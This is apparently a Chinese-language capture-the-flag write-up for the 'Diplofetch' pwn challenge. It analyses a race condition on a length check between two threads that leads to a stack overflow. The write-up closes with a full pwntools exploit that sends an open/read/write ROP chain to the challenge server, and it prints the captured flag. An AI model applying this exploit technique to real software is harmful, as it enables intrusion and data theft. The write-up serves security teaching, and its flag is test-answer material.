---
title: "Diplofetch"
date: 2026-12-20
weight: 8
tags:
  - "Geek2026"
  - "Pwn"
  - "week3"
  - "中等"
  - "竞态"
  - "ret2plt"
  - "ORW"
link: https://www.ctfplus.cn/problem-detail/2130585395467915264/description?problemBankId=2130585360722300928
---
1. 使用`DIE`打开文件，确认未加壳，`AMD64`架构，使用`C`语言编写；
2. 使用`checksec`检查保护，确认`RELRO`完全开启，存在栈金丝雀，`NX`开启，而`PIE`关闭；
	<img src="img-01.png" alt="" loading="lazy">
3. 使用`IDA`打开程序，静态分析：
	1. `main`函数：
		1. 先调用`prime_plt`函数调用一次`open`、`read`、`write`函数，而后释放`fd`；
		2. 调用`install_exec_deny_filter`禁用`execve`和`execveat`；
		3. 进入循环，打印目录并读入一行（长度限制为`32`），取输入的第一个字符进行目录跳转：
			- `1`：`stage_payload`
			- `2`：`set_length`
			- `3`：`launch_worker`
			- `4`：`phase_name`：可知`task_phase`对应关系为`0->IDLE；1->RUNNING；2->CHECKED；3->DONE；4->REJECTED`；
			- `5`：退出程序；
			- `other`：继续循环。
	2. `stage_payload`：
		1. 要求`task_phase`不能为`1`或`2`，而后将用户输入（输入长度要求为`0x600`及以下的偶数，确保每两个`16`进制字符正常解析为一个对应字符）读入缓冲区，，此处无栈溢出漏洞；
		2. 读入`0x600`以内字符并写入`task_payload`；
			```c
			if ( !read_line(input, 0x608) )             // 长度限制0x608，无法溢出
		      exit(0);
		    legnth = strlen(input);
		    if ( (length & 1) != 0 || lenth > 0x601 )    // 长度不能为奇数，且不能大于0x601
		    {
		      puts("invalid payload");
		    }
		    else
		    {
		      for ( i = 0; i < length >> 1; ++i )        // 即只读input的偶数索引，且每次读两个
		      {
		        if ( sscanf(&input[2 * i], "%2x", &phase_buf) != 1 )// 每次从input读两个16进制字符（对应一个char），再写入phase_buf
		        {
		          puts("invalid payload");
		          return v7 - __readfsqword(0x28u);
		        }
		        *(i + 0x404180) = phase_buf;            // task_payload基址为0x404180，此处将phase_buf低8位对应整数写入task_payload，即task_payload[i]=phase_buf
		      }
		      if ( length <= 0x5FF )                     // 长度小于0x600时
		        memset(((length >> 1) + 0x404180), 0, 768 - (length >> 1));// 保证task_payload未写入部分为0
		      printf("task staged: %zu bytes\n", length >> 1);
		    }
			```
	3. `set_lenth`：
		1. 读入`32`字节存入`input[40]`，无栈溢出漏洞；
		2. 将用户输入解析成十进制数；
		3. 若无“数值溢出、未解析到数字、尾部有未读入字符（垃圾字符）、超`0x300`限制”的情况，则将输入值写入`declared_length`。
	4. `launch_worker`：创建新线程。
		```c
		if ( worker_joinable )                        // 若线程未回收
	    {
	    pthread_join(worker, 0);                    // 回收线程
	    worker_joinable = 0;
	    }
	    task_phase[0] = 1;                            // 将phase_name设置为RUNNING
	    if ( !pthread_attr_init(&attr) )              // 初始化
	    {
	    if ( pthread_attr_setstack(&attr, &worker_stack, 0x10000u) )// 以worker_stack为起点，在.bss段指定0x10000B空间作为栈空间
	    {
	      pthread_attr_destroy(&attr);              // 若栈空间设置失败，销毁属性对象（不是线程），phase_name改为REJECTED并返回
	      task_phase[0] = 4;
	      puts("worker unavailable");
	      return v3 - __readfsqword(0x28u);
	    }
	    ret_val = pthread_create(&worker, &attr, validate_task, 0);// 创建线程，线程入口为validate_task
	    pthread_attr_destroy(&attr);                // 销毁属性对象
	    if ( !ret_val )                             // 若线程创建成功
	    {
	      worker_joinable = 1;
	      puts("validation launched");
	      return v3 - __readfsqword(0x28u);
	    }
	    }
	    task_phase[0] = 4;                            // phase_name改为REJECTED
	    puts("worker unavailable");
		```
	5. `validate_task`：栈溢出漏洞线程。
		1. 若`declared_length`（由`set_length`函数设置）不大于`0x40`，将`phase_name`设置为`CHECKED`并暂停该线程`120~320ms`；
		2. 苏醒后，再次比较若`declared_length`（由`set_lenth`函数设置）不大于`0x300`，将`task_payload`中最多`declared_length`字节写入缓冲区`buf`并将`phase_name`设置为`DONE`；
		3. 若上述比较不通过，则将`phase_name`设置为`REJECTED`并返回。
		<img src="img-02.png" alt="" loading="lazy">
4. 漏洞分析：
	1. `execve`禁用、文件给出`open、read、write`三个函数，故使用`open+read+write`方案；
	2. `validate_task`函数中，第一次检查的长度限制为`0x40`，确保的是写入长度不超过本函数栈帧缓冲区，而第二次检查的长度限制为`0x300`，确保的是读取长度不超过`task_payload`范围；
	3. `validate_task`函数没有设置栈金丝雀，可直接从缓冲区溢出到`rbp_saved`、`ret_addr`；
	4. `validate_task`函数两次检查中途存在`120~320ms`的休眠，在此期间主线程可以正常运行（`validate_task`函数所在线程是独立于主线程运行的）；
	5. 对于`set_length`函数，不检查`task_phase`，故可在`validate_task`函数休眠期间篡改`declared_length`变量的值，第一次检查前设置为`0x00~0x40`区间，休眠期间（第一次检查后~第二次检查前）更新为`payload_length~0x300`区间，即可向`validate_task`函数缓冲区完整写入`payload`；
	6. `stage_payload`函数会检查`task_phase`，仅在`0->IDLE`、`3->DONE`及`4->REJECTED`状态才可写入`task_payload`。
5. 利用流程：
	1. `payload`构造：
		1. 覆盖缓冲区：`b'a' * (0x40 + 0x08)`；
		2. 打开`flag`文件：`open_payload = p64(pop_rdi_addr) + p64(flag_path_addr) + p64(pop_rsi_addr) + p64(0) + p64(pop_rdx_addr) + p64(0) + p64(ret_addr) + p64(open_plt)`；
		3. 把`flag`读到`read_area_addr`：`read_payload = p64(pop_rdi_addr) + p64(3) + p64(pop_rsi_addr) + p64(read_area_addr) + p64(pop_rdx_addr) + p64(0x50) + p64(ret_addr) + p64(read_plt)`；
		4. 从`read_area_addr`输出`flag`：`write_payload = p64(pop_rdi_addr) + p64(1) + p64(pop_rsi_addr) + p64(read_area_addr) + p64(pop_rdx_addr) + p64(0x50) + p64(ret_addr) + p64(write_plt)`；
		5. `payload = padding + open_payload + read_payload + write_payload`。
	2. 写入`payload`：程序启动后，输入`1`跳转到`stage_payload`函数，输入`payload`的`16`进制形式，此时`task_phase`保持`.bss`段初始值`0`，程序自动将其写入`task_payload`并返回`main`函数；
	3. 第一次设置`declared_length`：输入`2`跳转到`set_length`，输入`0~64`范围内任意值；
	4. 启动`validate_task`函数线程：程序返回`main`后，输入`3`启动`validate_task`函数线程并返回`main`函数；
	5. 第二次设置`declared_length`：一次性输入`2\npayload_length\n`（避免两次`send`导致超时），跳转到`set_length`并重设`declared_length`为`payload`长度；
	6. 接受并打印程序输出；
	7. 完整`exp`：
		```python
		from pwn import *  
		  
		context.arch = "amd64"  
		context.log_level = "debug"  
		context.os = "linux"  
		  
		io = remote("nc1.ctfplus.cn", 12442)  
		  
		ret_addr = 0x4012A6  
		pop_rdi_addr = 0x4012AA  
		pop_rsi_addr = 0x4012AF  
		pop_rdx_addr = 0x4012B4  
		write_plt = 0x401080  
		read_plt = 0x4010F0  
		open_plt = 0x401180  
		flag_path_addr = 0x404010  
		read_area_addr = 0x404080  
		  
		padding = b"a" * (0x40+0x08)  
		  
		# 调用open  
		open_payload = p64(pop_rdi_addr) + p64(flag_path_addr) + p64(pop_rsi_addr) + p64(0) + p64(pop_rdx_addr) + p64(0) + p64(ret_addr) + p64(open_plt)  
		  
		# 调用read  
		read_payload = p64(pop_rdi_addr) + p64(3) + p64(pop_rsi_addr) + p64(read_area_addr) + p64(pop_rdx_addr) + p64(0x50) + p64(ret_addr) + p64(read_plt)  
		  
		# 调用write  
		write_payload = p64(pop_rdi_addr) + p64(1) + p64(pop_rsi_addr) + p64(read_area_addr) + p64(pop_rdx_addr) + p64(0x50) + p64(ret_addr) + p64(write_plt)  
		  
		payload = padding + open_payload + read_payload + write_payload  
		  
		io.sendlineafter(b"> ", b"1")  
		io.sendlineafter(b"payload hex: ", payload.hex().encode())  
		  
		io.sendlineafter(b"> ", b"2")  
		io.sendlineafter(b"copy length: ", b"64")  
		  
		io.sendlineafter(b"> ", b"3")  
		io.send(b"2\n768\n")  
		  
		io.recvuntil(b"SYC")  
		  
		print("SYC"+io.recvuntil(b"}", drop = False).decode())
		```
- 拿到`flag`：`SYC{5124a88a-b014-44cd-924b-b0a0c6c1d4f3}`。
	<img src="img-03.png" alt="" loading="lazy">